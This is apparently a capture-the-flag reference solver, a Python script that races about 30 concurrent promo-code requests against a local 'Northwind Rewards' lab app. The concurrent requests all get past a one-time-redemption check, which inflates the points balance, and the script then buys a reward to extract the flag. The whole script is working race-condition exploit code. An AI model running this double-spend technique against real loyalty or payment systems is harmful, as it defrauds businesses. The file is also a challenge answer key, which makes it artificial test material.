#!/usr/bin/env python3
"""
Reference solver for Northwind Rewards - race condition (promo double-spend).
Usage: python3 solve.py http://HOST:8004

Applying the WELCOME2026 promo once tops the balance at 3,000 points; the
Platinum reward costs 10,000. Firing many /promo requests concurrently makes
them all pass the "already redeemed?" check before any marks it used, so each
credits +1,000. Then redeem the Platinum reward to receive the flag as its code.
"""
import re
import sys
import threading

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8004").rstrip("/")
PROMO = "WELCOME2026"
N = 30                      # concurrent promo requests

s = requests.Session()
s.get(BASE + "/reset")     # fresh membership (2,000 points)

barrier = threading.Barrier(N)


def run():
    barrier.wait()         # line everyone up, then fire together
    try:
        s.post(BASE + "/promo", data={"code": PROMO}, timeout=10)
    except Exception:
        pass


threads = [threading.Thread(target=run) for _ in range(N)]
for t in threads:
    t.start()
for t in threads:
    t.join()

r = s.post(BASE + "/checkout", data={"item": "platinum"})
m = re.search(r"flag\{[^}]+\}", r.text)
print(m.group(0) if m else "no flag yet - raise N and retry")
